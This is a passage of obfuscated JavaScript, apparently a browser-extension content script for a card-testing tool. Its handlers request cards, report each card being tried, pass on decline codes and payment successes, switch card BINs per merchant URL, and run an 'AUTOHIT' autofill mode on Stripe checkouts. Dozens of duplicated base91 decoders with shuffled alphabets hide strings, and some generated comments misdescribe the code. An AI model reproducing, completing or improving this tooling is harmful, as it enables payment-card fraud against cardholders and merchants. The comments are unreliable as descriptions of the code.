          var base91Alphabet =
              'b3nZj%d>y^r?z1g5}AO,p#"SL7=4QYt]XWxB(H2[el9)!&c.~{mI<VGC08M6;PU@ki*D$savK`ENq|Fhf/RoTJ+uw:_',
            encodedText,
            encodedLength,
            outputBytes,
            valueBuffer,
            bitBuffer,
            lastValue,
            charIndex;
          encodedText = "" + (callArgument || "");
          encodedLength = encodedText.length;
          outputBytes = [];
          valueBuffer = 0;
          bitBuffer = 0;
          lastValue = -1;
          for (charIndex = 0; charIndex < encodedLength; charIndex++) {
            var charToValue = base91Alphabet.indexOf(encodedText[charIndex]);
            if (charToValue === -1) continue;
            if (lastValue < 0) {
              lastValue = charToValue;
            } else {
              lastValue += charToValue * 91;
              valueBuffer |= lastValue << bitBuffer;
              bitBuffer += (lastValue & 8191) > 88 ? 13 : 14;
              do {
                outputBytes.push(valueBuffer & 255);
                valueBuffer >>= 8;
                bitBuffer -= 8;
              } while (bitBuffer > 7);
              lastValue = -1;
            }
          }
          if (lastValue > -1) {
            outputBytes.push((valueBuffer | (lastValue << bitBuffer)) & 255);
          }
          return i4mzzn9(outputBytes);
        }
        /*
         * SUMMARY: Decodes a cached encoded key if not already decoded.
         */
        function getDecodedString(encodedKey) {
          if (typeof stringCache[encodedKey] === "undefined") {
            return (stringCache[encodedKey] = messageListener(charCode[encodedKey]));
          }
          return stringCache[encodedKey];
        }
        if (regexPattern.source !== window) {
          return;
        }
        if (!regexPattern.data || typeof regexPattern.data.type !== "string") {
          return;
        }
        const {
          ["type"]: alphabet,
          ["payload"]: localStateAlt,
          ["paymentInfo"]: _alphabet,
          ["card"]: __alphabet,
          ["declineCode"]: ___alphabet,
        } = regexPattern.data;
        switch (alphabet) {
          case "GET_PAYMENT_AGENT_STATUS":
            messageListener();
            break;
          case "GET_CARD":
            chrome.runtime.sendMessage(
              {
                ["type"]: "get_card",
              },
              /*
               * SUMMARY: Posts cross-frame messages. Takes one argument (callArgument). Returns computed values.
               */
              function (callArgument) {
                /*
                 * SUMMARY: Decodes base91 encoded data into bytes.
                 */
                function sentMessageHandler(callArgumentAlt) {
                  var base91Alphabet =
                      '%WiQeuM>5$&@pR=A0~P,6D3z{tE7KJ)(cvH4N*w!Bfg/.<ak`V8#2jm1+Y}X;sLUnhyrO?o:b"TdqlS]G^|9C_xF[ZI',
                    encodedText,
                    encodedLength,
                    outputBytes,
                    valueBuffer,
                    bufferSize,
                    lastValue,
                    charIndex;
                  encodedText = "" + (callArgumentAlt || "");
                  encodedLength = encodedText.length;
                  outputBytes = [];
                  valueBuffer = 0;
                  bufferSize = 0;
                  lastValue = -1;
                  for (charIndex = 0; charIndex < encodedLength; charIndex++) {
                    var charToIndex = base91Alphabet.indexOf(encodedText[charIndex]);
                    if (charToIndex === -1) continue;
                    if (lastValue < 0) {
                      lastValue = charToIndex;
                    } else {
                      lastValue += charToIndex * 91;
                      valueBuffer |= lastValue << bufferSize;
                      bufferSize += (lastValue & 8191) > 88 ? 13 : 14;
                      do {
                        outputBytes.push(valueBuffer & 255);
                        valueBuffer >>= 8;
                        bufferSize -= 8;
                      } while (bufferSize > 7);
                      lastValue = -1;
                    }
                  }
                  if (lastValue > -1) {
                    outputBytes.push((valueBuffer | (lastValue << bufferSize)) & 255);
                  }
                  return i4mzzn9(outputBytes);
                }
                /*
                 * SUMMARY: Returns cached decoded string or decodes and caches it.
                 */
                function getDecodedString(encodedKey) {
                  if (typeof stringCache[encodedKey] === "undefined") {
                    return (stringCache[encodedKey] = sentMessageHandler(charCode[encodedKey]));
                  }
                  return stringCache[encodedKey];
                }
                if (chrome.runtime.lastError) {
                  return;
                }
                if (callArgument && callArgument.card) {
                  /*
                   * SUMMARY: Decodes base91 encoded data into bytes.
                   */
                  function sentMessageHandlerAlt(callArgumentAlt) {
                    var base91Alphabet =
                        'i"a.H79&6Guh=!P(rjXTvV`MnL?,B{ODeZ^)b5<d/#@Cg_1;QoI8}U4wlzxRsFN$A|J0>3tEp*+:mycqS]kYWK[%2~f',
                      encodedText,
                      encodedLength,
                      outputBytes,
                      valueBuffer,
                      bufferSize,
                      lastValue,
                      charIndex;
                    encodedText = "" + (callArgumentAlt || "");
                    encodedLength = encodedText.length;
                    outputBytes = [];
                    valueBuffer = 0;
                    bufferSize = 0;
                    lastValue = -1;
                    for (charIndex = 0; charIndex < encodedLength; charIndex++) {
                      var charToIndex = base91Alphabet.indexOf(encodedText[charIndex]);
                      if (charToIndex === -1) continue;
                      if (lastValue < 0) {
                        lastValue = charToIndex;
                      } else {
                        lastValue += charToIndex * 91;
                        valueBuffer |= lastValue << bufferSize;
                        bufferSize += (lastValue & 8191) > 88 ? 13 : 14;
                        do {
                          outputBytes.push(valueBuffer & 255);
                          valueBuffer >>= 8;
                          bufferSize -= 8;
                        } while (bufferSize > 7);
                        lastValue = -1;
                      }
                    }
                    if (lastValue > -1) {
                      outputBytes.push((valueBuffer | (lastValue << bufferSize)) & 255);
                    }
                    return i4mzzn9(outputBytes);
                  }
                  /*
                   * SUMMARY: Decodes a cached string using Base91 encoding.
                   */
                  function getDecodedString(encodedKey) {
                    if (typeof stringCache[encodedKey] === "undefined") {
                      return (stringCache[encodedKey] = sentMessageHandlerAlt(charCode[encodedKey]));
                    }
                    return stringCache[encodedKey];
                  }
                  window.postMessage(
                    {
                      ["type"]: "CARD_DATA",
                      ["card"]: callArgument.card,
                    },
                    "*",
                  );
                  messageListener();
                } else {
                  /*
                   * SUMMARY: Decodes base91 encoded data into bytes.
                   */
                  function sentMessageHandlerAlt(callArgumentAlt) {
                    var base91Alphabet =
                        'BMtPJnTqiHAlDEkh9FCjQZemOISYUVgdrfXspKcbGLv+=;$NR4^oW_a:51|!0&#<8z{}3y~76]*?%[`2,x>w.@/u()"',
                      encodedText,
                      encodedLength,
                      outputBytes,
                      valueBuffer,
                      bufferSize,
                      lastValue,
                      charIndex;
                    encodedText = "" + (callArgumentAlt || "");
                    encodedLength = encodedText.length;
                    outputBytes = [];
                    valueBuffer = 0;
                    bufferSize = 0;
                    lastValue = -1;
                    for (charIndex = 0; charIndex < encodedLength; charIndex++) {
                      var charToIndex = base91Alphabet.indexOf(encodedText[charIndex]);
                      if (charToIndex === -1) continue;
                      if (lastValue < 0) {
                        lastValue = charToIndex;
                      } else {
                        lastValue += charToIndex * 91;
                        valueBuffer |= lastValue << bufferSize;
                        bufferSize += (lastValue & 8191) > 88 ? 13 : 14;
                        do {
                          outputBytes.push(valueBuffer & 255);
                          valueBuffer >>= 8;
                          bufferSize -= 8;
                        } while (bufferSize > 7);
                        lastValue = -1;
                      }
                    }
                    if (lastValue > -1) {
                      outputBytes.push((valueBuffer | (lastValue << bufferSize)) & 255);
                    }
                    return i4mzzn9(outputBytes);
                  }
                  /*
                   * SUMMARY: Decodes a cached encoded key if not already decoded.
                   */
                  function getDecodedString(encodedKey) {
                    if (typeof stringCache[encodedKey] === "undefined") {
                      return (stringCache[encodedKey] = sentMessageHandlerAlt(charCode[encodedKey]));
                    }
                    return stringCache[encodedKey];
                  }
                  window.postMessage(
                    {
                      ["type"]: "NO_MORE_CARDS",
                    },
                    "*",
                  );
                }
              },
            );
            break;
          case "CARD_BEING_TRIED":
            if (__alphabet) {
              /*
               * SUMMARY: Decodes base91 encoded text into bytes.
               */
              function messageListenerAlt(callArgument) {
                var base91Alphabet =
                    'cAmPO)y^LMX`_=:9qQY1#sB(whbgjx~k>IGu07eJE&W/;H<4*,}$2!FTi?K8{DR%t.o5daUz]3V"|nv[@6ZSCplfrN+',
                  encodedText,
                  encodedLength,
                  outputBytes,
                  valueBuffer,
                  bufferSize,
                  lastValue,
                  charIndex;
                encodedText = "" + (callArgument || "");
                encodedLength = encodedText.length;
                outputBytes = [];
                valueBuffer = 0;
                bufferSize = 0;
                lastValue = -1;
                for (charIndex = 0; charIndex < encodedLength; charIndex++) {
                  var charToIndex = base91Alphabet.indexOf(encodedText[charIndex]);
                  if (charToIndex === -1) continue;
                  if (lastValue < 0) {
                    lastValue = charToIndex;
                  } else {
                    lastValue += charToIndex * 91;
                    valueBuffer |= lastValue << bufferSize;
                    bufferSize += (lastValue & 8191) > 88 ? 13 : 14;
                    do {
                      outputBytes.push(valueBuffer & 255);
                      valueBuffer >>= 8;
                      bufferSize -= 8;
                    } while (bufferSize > 7);
                    lastValue = -1;
                  }
                }
                if (lastValue > -1) {
                  outputBytes.push((valueBuffer | (lastValue << bufferSize)) & 255);
                }
                return i4mzzn9(outputBytes);
              }
              /*
               * SUMMARY: Returns cached decoded string or decodes and caches it.
               */
              function getDecodedString(encodedKey) {
                if (typeof stringCache[encodedKey] === "undefined") {
                  return (stringCache[encodedKey] = messageListenerAlt(charCode[encodedKey]));
                }
                return stringCache[encodedKey];
              }
              chrome.runtime.sendMessage({
                ["type"]: "CARD_BEING_TRIED",
                ["card"]: __alphabet,
              });
              messageListener();
            }
            break;
          case "PAYMENT_SUCCESS":
            chrome.runtime.sendMessage({
              ["type"]: "PAYMENT_SUCCESS",
            });
            break;
          case "PAYMENT_SUCCESS_DATA":
            chrome.runtime.sendMessage({
              ["type"]: "PAYMENT_SUCCESS_DATA",
              ["paymentInfo"]: _alphabet,
            });
            break;
          case "DECLINE_CODE":
            if (___alphabet) {
              /*
               * SUMMARY: Decodes base91 encoded data into bytes.
               */
              function messageListenerAlt(callArgument) {
                var base91Alphabet =
                    '3</,^]Sya;&}jN`Kmr#(8+i4g?!nZQWpHow[ABG@c~U9vlfh2b|PL{TV1E"O_%I>DMkz$:Ye)5.xR0Xtus7qJC*=F6d',
                  encodedText,
                  encodedLength,
                  outputBytes,
                  valueBuffer,
                  bitBuffer,
                  lastValue,
                  charIndex;
                encodedText = "" + (callArgument || "");
                encodedLength = encodedText.length;
                outputBytes = [];
                valueBuffer = 0;
                bitBuffer = 0;
                lastValue = -1;
                for (charIndex = 0; charIndex < encodedLength; charIndex++) {
                  var charToValue = base91Alphabet.indexOf(encodedText[charIndex]);
                  if (charToValue === -1) continue;
                  if (lastValue < 0) {
                    lastValue = charToValue;
                  } else {
                    lastValue += charToValue * 91;
                    valueBuffer |= lastValue << bitBuffer;
                    bitBuffer += (lastValue & 8191) > 88 ? 13 : 14;
                    do {
                      outputBytes.push(valueBuffer & 255);
                      valueBuffer >>= 8;
                      bitBuffer -= 8;
                    } while (bitBuffer > 7);
                    lastValue = -1;
                  }
                }
                if (lastValue > -1) {
                  outputBytes.push((valueBuffer | (lastValue << bitBuffer)) & 255);
                }
                return i4mzzn9(outputBytes);
              }
              /*
               * SUMMARY: Returns cached decoded string or decodes and caches it.
               */
              function getDecodedString(encodedKey) {
                if (typeof stringCache[encodedKey] === "undefined") {
                  return (stringCache[encodedKey] = messageListenerAlt(charCode[encodedKey]));
                }
                return stringCache[encodedKey];
              }
              chrome.runtime.sendMessage({
                ["type"]: "DECLINE_CODE",
                ["code"]: ___alphabet,
              });
            }
            break;
          case "GET_MODE":
            chrome.runtime.sendMessage(
              {
                ["type"]: "GET_MODE",
              },
              /*
               * SUMMARY: Posts cross-frame messages. Takes one argument (callArgument). Returns computed values.
               */
              function (callArgument) {
                if (chrome.runtime.lastError) {
                  /*
                   * SUMMARY: Decodes base91 encoded text into bytes.
                   */
                  function sentMessageHandler(callArgumentAlt) {
                    var base91Alphabet =
                        'd<cHqarkOgGZsloz}`/$xfP:(A84WhiC~y?0Bm>LYDt"nXUu]M|6!1je&,*FvT2pV7{J+[IbEw3_=Q9%^.@#KSNR5);',
                      encodedText,
                      encodedLength,
                      outputBytes,
                      valueBuffer,
                      bufferSize,
                      lastValue,
                      charIndex;
                    encodedText = "" + (callArgumentAlt || "");
                    encodedLength = encodedText.length;
                    outputBytes = [];
                    valueBuffer = 0;
                    bufferSize = 0;
                    lastValue = -1;
                    for (charIndex = 0; charIndex < encodedLength; charIndex++) {
                      var charToIndex = base91Alphabet.indexOf(encodedText[charIndex]);
                      if (charToIndex === -1) continue;
                      if (lastValue < 0) {
                        lastValue = charToIndex;
                      } else {
                        lastValue += charToIndex * 91;
                        valueBuffer |= lastValue << bufferSize;
                        bufferSize += (lastValue & 8191) > 88 ? 13 : 14;
                        do {
                          outputBytes.push(valueBuffer & 255);
                          valueBuffer >>= 8;
                          bufferSize -= 8;
                        } while (bufferSize > 7);
                        lastValue = -1;
                      }
                    }
                    if (lastValue > -1) {
                      outputBytes.push((valueBuffer | (lastValue << bufferSize)) & 255);
                    }
                    return i4mzzn9(outputBytes);
                  }
                  /*
                   * SUMMARY: Returns cached decoded string or decodes and caches it.
                   */
                  function getDecodedString(encodedKey) {
                    if (typeof stringCache[encodedKey] === "undefined") {
                      return (stringCache[encodedKey] = sentMessageHandler(charCode[encodedKey]));
                    }
                    return stringCache[encodedKey];
                  }
                  window.postMessage(
                    {
                      ["type"]: "CURRENT_MODE",
                      ["mode"]: "AUTOHIT",
                    },
                    "*",
                  );
                  return;
                }
                if (callArgument && callArgument.mode) {
                  /*
                   * SUMMARY: Decodes base91 encoded text into bytes.
                   */
                  function sentMessageHandler(callArgumentAlt) {
                    var base91Alphabet =
                        'Y(G&`*6hDr;Cut#SPZ/vJ%583^<)7@0Rp$g.:ILEjcw=,BTHq9~VsQ+>yAOd{n|FX"xzfM!1_}4]?U[2aiWoekbNlmK',
                      encodedText,
                      encodedLength,
                      outputBytes,
                      valueBuffer,
                      bufferSize,
                      lastValue,
                      charIndex;
                    encodedText = "" + (callArgumentAlt || "");
                    encodedLength = encodedText.length;
                    outputBytes = [];
                    valueBuffer = 0;
                    bufferSize = 0;
                    lastValue = -1;
                    for (charIndex = 0; charIndex < encodedLength; charIndex++) {
                      var charToIndex = base91Alphabet.indexOf(encodedText[charIndex]);
                      if (charToIndex === -1) continue;
                      if (lastValue < 0) {
                        lastValue = charToIndex;
                      } else {
                        lastValue += charToIndex * 91;
                        valueBuffer |= lastValue << bufferSize;
                        bufferSize += (lastValue & 8191) > 88 ? 13 : 14;
                        do {
                          outputBytes.push(valueBuffer & 255);
                          valueBuffer >>= 8;
                          bufferSize -= 8;
                        } while (bufferSize > 7);
                        lastValue = -1;
                      }
                    }
                    if (lastValue > -1) {
                      outputBytes.push((valueBuffer | (lastValue << bufferSize)) & 255);
                    }
                    return i4mzzn9(outputBytes);
                  }
                  /*
                   * SUMMARY: Decodes a cached string using Base91 encoding.
                   */
                  function getDecodedString(encodedKey) {
                    if (typeof stringCache[encodedKey] === "undefined") {
                      return (stringCache[encodedKey] = sentMessageHandler(charCode[encodedKey]));
                    }
                    return stringCache[encodedKey];
                  }
                  window.postMessage(
                    {
                      ["type"]: "CURRENT_MODE",
                      ["mode"]: callArgument.mode,
                    },
                    "*",
                  );
                } else {
                  /*
                   * SUMMARY: Decodes base91 encoded text into bytes.
                   */
                  function sentMessageHandler(callArgumentAlt) {
                    var base91Alphabet =
                        '_JPmNHbRZksdQMz0Kr$eY3^<2.[A>@?FO]uWpn5#:S6Thtl+igvDG%(Uw}x1&98|EBa;cf~Coj*XI=V{7"4y/)!`qL,',
                      encodedText,
                      encodedLength,
                      outputBytes,
                      valueBuffer,
                      bufferSize,
                      lastValue,
                      charIndex;
                    encodedText = "" + (callArgumentAlt || "");
                    encodedLength = encodedText.length;
                    outputBytes = [];
                    valueBuffer = 0;
                    bufferSize = 0;
                    lastValue = -1;
                    for (charIndex = 0; charIndex < encodedLength; charIndex++) {
                      var charToIndex = base91Alphabet.indexOf(encodedText[charIndex]);
                      if (charToIndex === -1) continue;
                      if (lastValue < 0) {
                        lastValue = charToIndex;
                      } else {
                        lastValue += charToIndex * 91;
                        valueBuffer |= lastValue << bufferSize;
                        bufferSize += (lastValue & 8191) > 88 ? 13 : 14;
                        do {
                          outputBytes.push(valueBuffer & 255);
                          valueBuffer >>= 8;
                          bufferSize -= 8;
                        } while (bufferSize > 7);
                        lastValue = -1;
                      }
                    }
                    if (lastValue > -1) {
                      outputBytes.push((valueBuffer | (lastValue << bufferSize)) & 255);
                    }
                    return i4mzzn9(outputBytes);
                  }
                  /*
                   * SUMMARY: Decodes a cached string using Base91 encoding.
                   */
                  function getDecodedString(encodedKey) {
                    if (typeof stringCache[encodedKey] === "undefined") {
                      return (stringCache[encodedKey] = sentMessageHandler(charCode[encodedKey]));
                    }
                    return stringCache[encodedKey];
                  }
                  window.postMessage(
                    {
                      ["type"]: "CURRENT_MODE",
                      ["mode"]: "AUTOHIT",
                    },
                    "*",
                  );
                }
              },
            );
            break;
          case "GET_STRIPE_BG_COLOR":
            chrome.storage.local.get(
              ["stripeBgColor"],
              /*
               * SUMMARY: Posts cross-frame messages. Takes one argument (callArgument). Returns computed values.
               */
              function (callArgument) {
                /*
                 * SUMMARY: Decodes base91 encoded data into bytes.
                 */
                function internalHelperSecond(callArgumentAlt) {
                  var base91Alphabet =
                      'dfLDg/SbT5sA"E^<rn=whCxzi{k3M0Rql@c9W:4U7IZ+Ne!`?|jYoOQ%J)PVBFHKG6pat[(&m#y1},vu>]28$~*._X;',
                    encodedText,
                    encodedLength,
                    outputBytes,
                    valueBuffer,
                    bitBuffer,
                    lastValue,
                    charIndex;
                  encodedText = "" + (callArgumentAlt || "");
                  encodedLength = encodedText.length;
                  outputBytes = [];
                  valueBuffer = 0;
                  bitBuffer = 0;
                  lastValue = -1;
                  for (charIndex = 0; charIndex < encodedLength; charIndex++) {
                    var charToValue = base91Alphabet.indexOf(encodedText[charIndex]);
                    if (charToValue === -1) continue;
                    if (lastValue < 0) {
                      lastValue = charToValue;
                    } else {
                      lastValue += charToValue * 91;
                      valueBuffer |= lastValue << bitBuffer;
                      bitBuffer += (lastValue & 8191) > 88 ? 13 : 14;
                      do {
                        outputBytes.push(valueBuffer & 255);
                        valueBuffer >>= 8;
                        bitBuffer -= 8;
                      } while (bitBuffer > 7);
                      lastValue = -1;
                    }
                  }
                  if (lastValue > -1) {
                    outputBytes.push((valueBuffer | (lastValue << bitBuffer)) & 255);
                  }
                  return i4mzzn9(outputBytes);
                }
                /*
                 * SUMMARY: Decodes a cached string using Base91 encoding.
                 */
                function getDecodedString(encodedKey) {
                  if (typeof stringCache[encodedKey] === "undefined") {
                    return (stringCache[encodedKey] = internalHelperSecond(charCode[encodedKey]));
                  }
                  return stringCache[encodedKey];
                }
                const stripebgcolorMap = callArgument.stripeBgColor || "#000000";
                window.postMessage(
                  {
                    ["type"]: "STRIPE_BG_COLOR_RESPONSE",
                    ["color"]: stripebgcolorMap,
                  },
                  "*",
                );
              },
            );
            break;
          case "CHECK_BUSINESS_URL_BIN":
            if (regexPattern.data.businessUrl) {
              /*
               * SUMMARY: Decodes base91 encoded data into bytes.
               */
              function messageListenerAlt(callArgument) {
                var base91Alphabet =
                    'fFaG>cuK7*.;lXx]q3p_:!)B$Rve(<DPIwWU5J+|b}LH~ot&%M9?r=yN8/[hA,d"iOgQV4zC@2s#Enm`k^SjT0Y1{6Z',
                  encodedText,
                  encodedLength,
                  outputBytes,
                  valueBuffer,
                  bitBuffer,
                  lastValue,
                  charIndex;
                encodedText = "" + (callArgument || "");
                encodedLength = encodedText.length;
                outputBytes = [];
                valueBuffer = 0;
                bitBuffer = 0;
                lastValue = -1;
                for (charIndex = 0; charIndex < encodedLength; charIndex++) {
                  var charToValue = base91Alphabet.indexOf(encodedText[charIndex]);
                  if (charToValue === -1) continue;
                  if (lastValue < 0) {
                    lastValue = charToValue;
                  } else {
                    lastValue += charToValue * 91;
                    valueBuffer |= lastValue << bitBuffer;
                    bitBuffer += (lastValue & 8191) > 88 ? 13 : 14;
                    do {
                      outputBytes.push(valueBuffer & 255);
                      valueBuffer >>= 8;
                      bitBuffer -= 8;
                    } while (bitBuffer > 7);
                    lastValue = -1;
                  }
                }
                if (lastValue > -1) {
                  outputBytes.push((valueBuffer | (lastValue << bitBuffer)) & 255);
                }
                return i4mzzn9(outputBytes);
              }
              /*
               * SUMMARY: Decodes a cached string using Base91 encoding.
               */
              function getDecodedString(encodedKey) {
                if (typeof stringCache[encodedKey] === "undefined") {
                  return (stringCache[encodedKey] = messageListenerAlt(charCode[encodedKey]));
                }
                return stringCache[encodedKey];
              }
              chrome.runtime.sendMessage({
                ["type"]: "CHECK_BUSINESS_URL_BIN",
                ["businessUrl"]: regexPattern.data.businessUrl,
              });
            }
            break;
          case "USE_TEMP_BIN":
            if (regexPattern.data.bin && regexPattern.data.businessUrl) {
              /*
               * SUMMARY: Decodes base91 encoded data into bytes.
               */
              function messageListenerAlt(callArgument) {
                var base91Alphabet =
                    'D%CtrOEb7(`[]s=u:Y/)VfM#?g.G|5e8Q0oh1>ScJl^v;Td&I+PyHx*"B{miKX@4_wa3jqNz!$R<kAUL2,}F6nWZ9p~',
                  encodedText,
                  encodedLength,
                  outputBytes,
                  valueBuffer,
                  bitBuffer,
                  lastValue,
                  charIndex;
                encodedText = "" + (callArgument || "");
                encodedLength = encodedText.length;
                outputBytes = [];
                valueBuffer = 0;
                bitBuffer = 0;
                lastValue = -1;
                for (charIndex = 0; charIndex < encodedLength; charIndex++) {
                  var charToValue = base91Alphabet.indexOf(encodedText[charIndex]);
                  if (charToValue === -1) continue;
                  if (lastValue < 0) {
                    lastValue = charToValue;
                  } else {
                    lastValue += charToValue * 91;
                    valueBuffer |= lastValue << bitBuffer;
                    bitBuffer += (lastValue & 8191) > 88 ? 13 : 14;
                    do {
                      outputBytes.push(valueBuffer & 255);
                      valueBuffer >>= 8;
                      bitBuffer -= 8;
                    } while (bitBuffer > 7);
                    lastValue = -1;
                  }
                }
                if (lastValue > -1) {
                  outputBytes.push((valueBuffer | (lastValue << bitBuffer)) & 255);
                }
                return i4mzzn9(outputBytes);
              }
              /*
               * SUMMARY: Decodes a cached string using Base91 encoding.
               */
              function getDecodedString(encodedKey) {
                if (typeof stringCache[encodedKey] === "undefined") {
                  return (stringCache[encodedKey] = messageListenerAlt(charCode[encodedKey]));
                }
                return stringCache[encodedKey];
              }
              chrome.runtime.sendMessage({
                ["type"]: "SET_TEMP_BIN",
                ["bin"]: regexPattern.data.bin,
                ["businessUrl"]: regexPattern.data.businessUrl,
              });
            }
            break;
          case "USE_DEFAULT_BIN":
            chrome.runtime.sendMessage({
              ["type"]: "USE_DEFAULT_BIN",
            });
            break;
          case "GET_AUTOFILL_DELAY":
            chrome.storage.local.get(
              ["autofillDelay"],
              /*
               * SUMMARY: Reads and writes web storage, then posts cross-frame messages. Takes one argument (callArgument). Returns computed values.
               */
              function (callArgument) {
                /*
                 * SUMMARY: Decodes base91 encoded data into bytes.
                 */
                function internalHelperSecond(callArgumentAlt) {
                  var base91Alphabet =
                      'qPROrE.us%}If5MF]UGXV{C|kTgZS74$+n_~v#(=dAQiz"B38tJjWmbo?L&;wN<xH>yYphDKca,e6)!^201*/`[:9@l',
                    encodedText,
                    encodedLength,
                    outputBytes,
                    valueBuffer,
                    bitBuffer,
                    lastValue,
                    charIndex;
                  encodedText = "" + (callArgumentAlt || "");
                  encodedLength = encodedText.length;
                  outputBytes = [];
                  valueBuffer = 0;
                  bitBuffer = 0;
                  lastValue = -1;
                  for (charIndex = 0; charIndex < encodedLength; charIndex++) {
                    var charToValue = base91Alphabet.indexOf(encodedText[charIndex]);
                    if (charToValue === -1) continue;
                    if (lastValue < 0) {
                      lastValue = charToValue;
                    } else {
                      lastValue += charToValue * 91;
                      valueBuffer |= lastValue << bitBuffer;
                      bitBuffer += (lastValue & 8191) > 88 ? 13 : 14;
                      do {
                        outputBytes.push(valueBuffer & 255);
                        valueBuffer >>= 8;
                        bitBuffer -= 8;
                      } while (bitBuffer > 7);
                      lastValue = -1;
                    }
                  }
                  if (lastValue > -1) {
                    outputBytes.push((valueBuffer | (lastValue << bitBuffer)) & 255);
                  }
                  return i4mzzn9(outputBytes);
                }
                /*
                 * SUMMARY: Decodes a cached string using Base91 encoding.
                 */
                function getDecodedString(encodedKey) {
                  if (typeof stringCache[encodedKey] === "undefined") {
                    return (stringCache[encodedKey] = internalHelperSecond(charCode[encodedKey]));
                  }
                  return stringCache[encodedKey];
                }
                /* 7000 => default autofill delay in ms */
                const autofilldelayMap = callArgument.autofillDelay || 0x1b58;
                /* 500 => threshold for reporting delay change */
                if (!window._lastReportedDelay || Math.abs(autofilldelayMap - window._lastReportedDelay) > 0x1f4) {
                  window._lastReportedDelay = autofilldelayMap;
                }
                try {
                  /*
                   * SUMMARY: Decodes base91 encoded data into bytes.
                   */
                  function internalHelperThird(callArgumentAlt) {
                    var base91Alphabet =
                        '~xw{mb#]q9"3H=(kMjnC+};Nc>BXF`A&Sf)1!WyTUh|D,E.20rQz8t$5dZ_*%6sRviOp?^a[KYVo:l@e4u<L/GPIJ7g',
                      encodedText,
                      encodedLength,
                      outputBytes,
                      valueBuffer,
                      bufferSize,
                      lastValue,
                      charIndex;
                    encodedText = "" + (callArgumentAlt || "");
                    encodedLength = encodedText.length;
                    outputBytes = [];
                    valueBuffer = 0;
                    bufferSize = 0;
                    lastValue = -1;
                    for (charIndex = 0; charIndex < encodedLength; charIndex++) {
                      var charToIndex = base91Alphabet.indexOf(encodedText[charIndex]);
                      if (charToIndex === -1) continue;
                      if (lastValue < 0) {
                        lastValue = charToIndex;
                      } else {
                        lastValue += charToIndex * 91;
                        valueBuffer |= lastValue << bufferSize;
                        bufferSize += (lastValue & 8191) > 88 ? 13 : 14;
                        do {
                          outputBytes.push(valueBuffer & 255);
                          valueBuffer >>= 8;
                          bufferSize -= 8;
                        } while (bufferSize > 7);
                        lastValue = -1;
                      }
                    }
                    if (lastValue > -1) {
                      outputBytes.push((valueBuffer | (lastValue << bufferSize)) & 255);
                    }
                    return i4mzzn9(outputBytes);
                  }
                  /*
                   * SUMMARY: Decodes a cached encoded key if not already decoded.
                   */
                  function getDecodedString(encodedKey) {
                    if (typeof stringCache[encodedKey] === "undefined") {
                      return (stringCache[encodedKey] = internalHelperThird(charCode[encodedKey]));
                    }
                    return stringCache[encodedKey];
                  }
                  localStorage.setItem("backup_autofill_delay", autofilldelayMap.toString());
                } catch (____alphabet) {
                  /*
                   * SUMMARY: Decodes base91 encoded data into bytes.
                   */
                  function internalHelperThird(callArgumentAlt) {
                    var base91Alphabet =
                        'HvA1q)0B~aOPD:xnu=>bN_4[,^G2hVsgT"Rcz{&X5/ep`ft*(LkEF9+K}QJZ.m!]UrC?#@6iw<SdoIMY87|jy$W3%;l',
                      encodedText,
                      encodedLength,
                      outputBytes,
                      valueBuffer,
                      bufferSize,
                      lastValue,
                      charIndex;
                    encodedText = "" + (callArgumentAlt || "");
                    encodedLength = encodedText.length;
                    outputBytes = [];
                    valueBuffer = 0;
                    bufferSize = 0;
                    lastValue = -1;
                    for (charIndex = 0; charIndex < encodedLength; charIndex++) {
                      var charToIndex = base91Alphabet.indexOf(encodedText[charIndex]);
                      if (charToIndex === -1) continue;
                      if (lastValue < 0) {
                        lastValue = charToIndex;
                      } else {
                        lastValue += charToIndex * 91;
                        valueBuffer |= lastValue << bufferSize;
                        bufferSize += (lastValue & 8191) > 88 ? 13 : 14;
                        do {
                          outputBytes.push(valueBuffer & 255);
                          valueBuffer >>= 8;
                          bufferSize -= 8;
                        } while (bufferSize > 7);
                        lastValue = -1;
                      }
                    }
                    if (lastValue > -1) {
                      outputBytes.push((valueBuffer | (lastValue << bufferSize)) & 255);
                    }
                    return i4mzzn9(outputBytes);
                  }
                  /*
                   * SUMMARY: Decodes a cached encoded key if not already decoded.
                   */
                  function getDecodedString(encodedKey) {
                    if (typeof stringCache[encodedKey] === "undefined") {
                      return (stringCache[encodedKey] = internalHelperThird(charCode[encodedKey]));
                    }
                    return stringCache[encodedKey];
                  }
                  console.error("[DataInjector] Failed to save to localStorage:", ____alphabet);
                }
                window.postMessage(
                  {
                    ["type"]: "AUTOFILL_DELAY_RESPONSE",
                    ["delay"]: autofilldelayMap,
                  },
                  "*",
                );
              },
            );
            break;
        }
      },
    );
    chrome.runtime.onMessage.addListener(
      /*
       * SUMMARY: Reads and writes web storage, then posts cross-frame messages. Takes 3 arguments (formField, callArgument, callback). Returns computed values.
       */
      (formField, callArgument, callback) => {
        /*
         * SUMMARY: Decodes base91 encoded data into bytes.
         */
        function addedListenerHandler(callArgumentAlt) {
          var base91Alphabet =
              'FGqanrlmXUKATgDoiOIMHbBRhCYZejWxs/.L|@SzPpc{4}uN%V<(J*tkQ$,1E6~f&_0)vy]32w["?;^5#=>+`78!9d:',
            encodedText,
            encodedLength,
            outputBytes,
            valueBuffer,
            bitBuffer,
            lastValue,
            charIndex;
          encodedText = "" + (callArgumentAlt || "");
          encodedLength = encodedText.length;
          outputBytes = [];
          valueBuffer = 0;
          bitBuffer = 0;
          lastValue = -1;
          for (charIndex = 0; charIndex < encodedLength; charIndex++) {
            var charToValue = base91Alphabet.indexOf(encodedText[charIndex]);
            if (charToValue === -1) continue;
            if (lastValue < 0) {
              lastValue = charToValue;
            } else {
              lastValue += charToValue * 91;
              valueBuffer |= lastValue << bitBuffer;
              bitBuffer += (lastValue & 8191) > 88 ? 13 : 14;
              do {
                outputBytes.push(valueBuffer & 255);
                valueBuffer >>= 8;
                bitBuffer -= 8;
              } while (bitBuffer > 7);
              lastValue = -1;
            }
          }
          if (lastValue > -1) {
            outputBytes.push((valueBuffer | (lastValue << bitBuffer)) & 255);
          }
          return i4mzzn9(outputBytes);
        }
        /*
         * SUMMARY: Decodes a cached encoded key if not already decoded.
         */
        function getDecodedString(encodedKey) {
          if (typeof stringCache[encodedKey] === "undefined") {
            return (stringCache[encodedKey] = addedListenerHandler(charCode[encodedKey]));
          }
          return stringCache[encodedKey];
        }
        if (formField.type === "INJECT_DATA") {
          addedListenerHandler(formField.data);
          callback({
            ["status"]: "success",
          });
        } else {
          /*
           * SUMMARY: Decodes base91 encoded data into bytes.
           */
          function addedListenerHandlerAlt(callArgumentAlt) {
            var base91Alphabet =
